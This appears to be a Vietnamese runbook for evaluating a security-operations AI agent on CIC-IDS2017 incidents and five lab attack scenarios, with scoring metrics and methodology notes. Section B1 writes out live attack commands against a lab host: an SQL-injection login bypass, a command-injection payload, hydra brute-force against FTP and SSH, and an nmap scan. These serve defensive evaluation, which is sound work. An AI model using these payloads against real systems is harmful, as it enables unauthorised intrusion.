# Đánh giá AI Agent (vấn đề A) — baseline single-shot và ReAct

`agent_eval.py` thay cho `evaluate_agent.py` cũ. Bản cũ suy ra đáp án từ rule `40112` và từ khóa của bộ dữ liệu tháng 11, nên bị overfit.

Bản mới chấm **tự động** theo **ground truth ghi sẵn trong file cases**, trên 2 bộ sự cố:

| Bộ | Ground truth | Công cụ của Agent | Đánh giá được |
|---|---|---|---|
| **CIC-IDS2017** (~40 sự cố) | Nhãn CIC, dùng bộ hiệu chỉnh | Alert IDS + bản ghi luồng (`cic/cic_agent_tools.py`), không có log máy chủ | Phân biệt tấn công và cảnh báo nhầm, loại tấn công, MITRE, đề xuất chặn, mức rủi ro, thời gian, độ ổn định |
| **Lab** (5 kịch bản) | Gán theo kịch bản tự thực hiện | Công cụ lab thật (Wazuh, rsyslog, Suricata) | Thêm: trạng thái Thành công/Thất bại/Thăm dò, thực thể then chốt (tài khoản bị chiếm…), so sánh với thời gian điều tra thủ công đo thật |

Các chỉ số được chấm (file `agent_eval_summary.json`):
- **phát hiện**: kết luận tấn công hay cảnh báo nhầm có đúng không. Kèm precision, recall, F1 và **FPR**.
- **loại**: `attack_type` cùng `mitre_technique` có chứa đúng loại tấn công không.
- **trạng thái**: chỉ chấm khi có đáp án (CIC chỉ có Infiltration, Portscan, BENIGN; lab có tất cả).
- **rủi ro**: `risk_level` có nằm trong tập chấp nhận không.
- **chặn**: `should_block_ip` có đúng không.
- **MITRE**: có ít nhất 1 mã kỹ thuật đúng không.
- **IP bịa**: tỷ lệ địa chỉ IP trong báo cáo không xuất hiện trong dữ liệu sự cố hay kết quả công cụ (đo ảo giác).
- **ổn định**: tỷ lệ sự cố mà các lần chạy lặp lại cho cùng kết luận.
- Thời gian, số lần gọi LLM, số lần gọi công cụ, tỷ lệ chạy thành công (lỗi API).

Agent có thêm trạng thái **"Không phải tấn công (Benign/False Positive)"**, áp dụng cho cả Agent đang chạy trên hệ thống. Baseline và ReAct dùng **cùng** hướng dẫn chọn trạng thái (`schemas.STATUS_GUIDE`) và cùng model LLM.

---
## A. CIC-IDS2017 — SOC CORE, thư mục `/opt/mini-soc/alert_grouping_stage2`

**A1. Tạo lại file sự cố CIC có Risk v2** (khoảng 11 giây):
```bash
cd /opt/mini-soc/alert_grouping_stage2 && .venv/bin/python cic/cic_eval_grouping.py --input /opt/mini-soc/cic/data/cic_alerts_labeled_corrected.jsonl --out /opt/mini-soc/cic/results_filtered_corrected --exclude-sig "TCPv4 invalid checksum"
```
**A2. Dựng kho dữ liệu điều tra** (alert và luồng, KHÔNG kèm nhãn; khoảng 2–4 phút, vài trăm MB):
```bash
cd /opt/mini-soc/alert_grouping_stage2 && .venv/bin/python cic/cic_store.py build --alerts /opt/mini-soc/cic/data/cic_alerts_labeled_corrected.jsonl --csv /opt/mini-soc/cic/labels/*.csv --out /opt/mini-soc/cic/data/cic_store.db --exclude-sig "TCPv4 invalid checksum"
```
Thử truy vấn sự cố reverse shell đầu tiên:
```bash
cd /opt/mini-soc/alert_grouping_stage2 && .venv/bin/python cic/cic_store.py query --db /opt/mini-soc/cic/data/cic_store.db --ip 192.168.10.8 --start "2017-07-07 00:19:00" --end "2017-07-07 00:21:00" | head -c 3000
```
**A3. Chọn sự cố và ground truth.** Gồm mọi sự cố chứa tấn công, 18 sự cố BENIGN điểm cao và 6 sự cố BENIGN ngẫu nhiên:
```bash
cd /opt/mini-soc/alert_grouping_stage2 && .venv/bin/python agent_eval.py cic-cases --gt /opt/mini-soc/cic/results_filtered_corrected/cic_incidents_gt.json --out eval_agent/agent_cases_cic.json
```
**A4. Kiểm thử toàn chuỗi bằng LLM giả** (không tốn hạn mức API):
```bash
cd /opt/mini-soc/alert_grouping_stage2 && .venv/bin/python tests/test_agent_eval.py --gt /opt/mini-soc/cic/results_filtered_corrected/cic_incidents_gt.json --store /opt/mini-soc/cic/data/cic_store.db --work /tmp/agent_eval_test
```
**A5. Chạy thử 2 sự cố với LLM thật** để xem thời gian và lỗi API:
```bash
cd /opt/mini-soc/alert_grouping_stage2 && MINISOC_CIC_STORE=/opt/mini-soc/cic/data/cic_store.db .venv/bin/python agent_eval.py run --cases eval_agent/agent_cases_cic.json --mode cic --runs eval_agent/cic_smoke.jsonl --reps 1 --limit 2
```
Xem Agent đã suy luận và gọi công cụ thế nào (để biết sai ở đâu):
```bash
cd /opt/mini-soc/alert_grouping_stage2 && .venv/bin/python agent_eval.py show --runs eval_agent/cic_smoke.jsonl --agent react --chars 500
```
**A6. Chạy đầy đủ** (khoảng 40 sự cố × 2 cách × 2 lần ≈ 400 lời gọi LLM). Nên chạy trong `tmux` hoặc qua đêm. Lệnh có thể **dừng và chạy lại để tiếp tục**: các lượt đã xong được bỏ qua, các lượt lỗi được chạy lại. Mặc định dùng **chuỗi model dự phòng giống hệt hệ thống** (`agent_service.build_chain`: model chính, rồi `GEMINI_FALLBACK_MODELS`, rồi `GROQ_FALLBACK_MODELS`, hoặc `LLM_CHAIN`):
- Model bị quá tải hoặc hết hạn mức (503/429) được tạm nghỉ 10 phút (tăng dần) và chương trình chuyển sang model kế tiếp.
- Baseline và ReAct của **cùng một sự cố, cùng một lần lặp luôn chạy bằng cùng một model**, để so sánh công bằng.
- Mỗi lượt ghi model thực tế đã trả lời (`model`) và nhãn cấu hình (`config` = model chính).
- Thêm `--model <tên>` (hoặc `--no-fallback`) để chỉ dùng đúng 1 model, khi muốn so sánh riêng từng model.
```bash
cd /opt/mini-soc/alert_grouping_stage2 && MINISOC_CIC_STORE=/opt/mini-soc/cic/data/cic_store.db .venv/bin/python agent_eval.py run --cases eval_agent/agent_cases_cic.json --mode cic --runs eval_agent/cic_runs.jsonl --reps 2
```
**A7. Chấm điểm:**
```bash
cd /opt/mini-soc/alert_grouping_stage2 && .venv/bin/python agent_eval.py score --cases eval_agent/agent_cases_cic.json --runs eval_agent/cic_runs.jsonl --out eval_agent/cic
```

---
## B. Lab — 5 kịch bản tiêu biểu

| # | Kịch bản (`--map`) | Trạng thái kỳ vọng | Thực thể then chốt |
|---|---|---|---|
| 1 | `sqli_bypass_success` | Thành công | `admin` |
| 2 | `cmd_injection_success` | Thành công | — |
| 3 | `ftp_brute_success` | Thành công | `ftpuser` |
| 4 | `nmap_scan` | Đang thăm dò | — |
| 5 | `ssh_brute_failed` | Thất bại | — |

**Quy tắc:**
- **KHÔNG tắt chặn tự động.** Agent chỉ đề xuất chặn; việc chặn thật cần người bấm phê duyệt trên Dashboard. Wazuh Active Response là một phần của hệ thống; dấu vết của nó (rule 651/652) là bằng chứng hợp lệ để Agent điều tra.
- Thứ tự trên được chọn để chặn tự động không làm hỏng kịch bản sau:
  - Nmap (rule 100200) khiến Gateway chặn Kali **10 phút**. Vì vậy làm Nmap sau 3 kịch bản web/FTP, rồi chờ **≥ 11 phút** mới làm SSH. Nếu không muốn chờ, gỡ sớm bằng nút **Gỡ chặn** trên Dashboard, mục "IP đang bị chặn".
  - SSH brute-force (rule 5712/5763) khiến Victim tự chặn Kali giữa chừng. Đây là hành vi đúng của hệ thống, nên làm SSH **cuối cùng**.
- Giữa các kịch bản còn lại cách nhau **≥ 5 phút**, để mỗi kịch bản thành 1 sự cố riêng: cùng IP Kali, sự cố đóng sau 60 giây yên lặng cộng độ trễ 120 giây.
- Ghi lại giờ bắt đầu từng kịch bản.
- Trước khi bắt đầu, kiểm tra Kali không đang bị chặn (Dashboard, mục "IP đang bị chặn").

**B1. KALI** (192.168.100.50), lần lượt theo thứ tự:
```bash
curl -s -o /dev/null -w "%{http_code}\n" -X POST http://10.0.0.10:8080/login --data-urlencode "username=admin' -- " --data-urlencode "password=x"
```
(kết quả `302` = vượt đăng nhập thành công)
```bash
curl -s -G http://10.0.0.10:8080/ping --data-urlencode "host=127.0.0.1; id; uname -a" | grep -E "uid=|Linux"
```
```bash
printf '123456\npassword\nadmin\nqwerty\nftp\nletmein\n12345678\nabc123\nftp@123456\n' > /tmp/ftp_pw.txt && hydra -l ftpuser -P /tmp/ftp_pw.txt -t 4 ftp://10.0.0.10
```
```bash
nmap -sS -sV -T4 -p 1-1000 10.0.0.10
```
Chờ ≥ 11 phút (hoặc gỡ chặn trên Dashboard), rồi:
```bash
printf '123456\npassword\nadmin\nqwerty\nletmein\n12345678\nabc123\niloveyou\nmonkey\ndragon\n' > /tmp/ssh_pw.txt && hydra -l dochien -P /tmp/ssh_pw.txt -t 4 ssh://10.0.0.10
```
Wordlist SSH toàn mật khẩu sai, nên kết quả kỳ vọng là "Thất bại". Kiểm tra mật khẩu thật của `dochien` **không** nằm trong danh sách này.

**B2. SOC CORE**: chờ khoảng 5 phút sau kịch bản cuối, rồi liệt kê sự cố trong 3 giờ gần nhất để lấy mã sự cố:
```bash
cd /opt/mini-soc/alert_grouping_stage2 && .venv/bin/python -c "import sqlite3,json,time; c=sqlite3.connect('soc.db'); [print(r[0], r[1], r[2], r[3], json.loads(r[4])['descriptions'][:2]) for r in c.execute('SELECT incident_id, alert_count, risk_score, risk_label, data FROM incidents WHERE start_ms > ? ORDER BY start_ms', ((time.time()-3*3600)*1000,))]"
```
**B3. Gán kịch bản cho từng sự cố** (thay các mã `INC-...` bằng mã thật):
```bash
cd /opt/mini-soc/alert_grouping_stage2 && .venv/bin/python agent_eval.py lab-cases --db soc.db --out eval_agent/agent_cases_lab.json --map INC-A=sqli_bypass_success:admin INC-B=cmd_injection_success INC-C=ftp_brute_success:ftpuser INC-D=nmap_scan INC-E=ssh_brute_failed
```
**B4. Đo thời gian điều tra THỦ CÔNG** (thay con số giả định 420 giây):
- Với mỗi sự cố, tự điều tra bằng Wazuh Dashboard, log `/var/log/remote` và Suricata, **không xem kết quả của AI**.
- Bấm giờ từ lúc mở sự cố đến lúc kết luận được loại tấn công, trạng thái và việc có cần chặn IP không.
- Ghi số giây vào file `eval_agent/manual_times.json`, ví dụ `{"INC-A": 240, "INC-B": 410}`.

**B5. Chạy và chấm điểm** (5 sự cố × 2 cách × 2 lần = 20 lượt):
```bash
cd /opt/mini-soc/alert_grouping_stage2 && .venv/bin/python agent_eval.py run --cases eval_agent/agent_cases_lab.json --mode lab --runs eval_agent/lab_runs.jsonl --reps 2
```
```bash
cd /opt/mini-soc/alert_grouping_stage2 && .venv/bin/python agent_eval.py score --cases eval_agent/agent_cases_lab.json --runs eval_agent/lab_runs.jsonl --out eval_agent/lab --manual-times eval_agent/manual_times.json
```

## Lưu ý khi viết báo cáo
- Nếu LLM trả JSON thiếu trường, cả Baseline và ReAct đều được gửi lại **đúng 1 lần** kèm lỗi kiểm tra để bổ sung (`schemas.parse_report`). Số lượt phải sửa được ghi ở cột `report_repairs`.
- Bối cảnh CIC (`CIC_CONTEXT`) được chỉnh **một lần** sau lượt chạy thử 2 sự cố, rồi cố định trước khi chạy đầy đủ: bổ sung hướng dẫn chung về dấu hiệu hành vi trong luồng mạng. Cần ghi rõ điều này trong báo cáo.
- Bảng điểm mặc định nhóm theo cấu hình và in phân bố "model thực tế". Dùng `score --group-by model` để tách theo từng model đã trả lời. Trong báo cáo cần nêu tỷ lệ lượt do model dự phòng trả lời.
- `gemini-3.5-flash-lite` bỏ qua tham số temperature, nên độ ổn định đo được phản ánh đúng cấu hình mặc định của model.
- **Ground truth CIC** được suy từ nhãn **theo quy tắc cố định** (`CIC_GT` trong `agent_eval.py`), không chỉnh theo kết quả. Sự cố tính là tấn công nếu chứa ≥ 1 alert mang nhãn tấn công; loại tấn công lấy theo nhãn nặng nhất. Trường `attack_share` lưu tỷ lệ alert tấn công trong sự cố.
- **Mối đe dọa đến độ tin cậy:** CIC-IDS2017 là bộ dữ liệu công khai nổi tiếng, LLM có thể "nhớ" ngày và IP của các đợt tấn công. Prompt không nêu tên bộ dữ liệu. Baseline và ReAct chịu cùng mức rủi ro này nên phép so sánh vẫn công bằng.
- Ở chế độ CIC, `check_abuseipdb` chạy offline (không có danh tiếng IP), vì IP của năm 2017 không còn ý nghĩa và cần kết quả lặp lại được.
- `evaluate_agent.py` cũ giữ lại để tham chiếu lịch sử. Số liệu báo cáo lấy từ `agent_eval.py`.
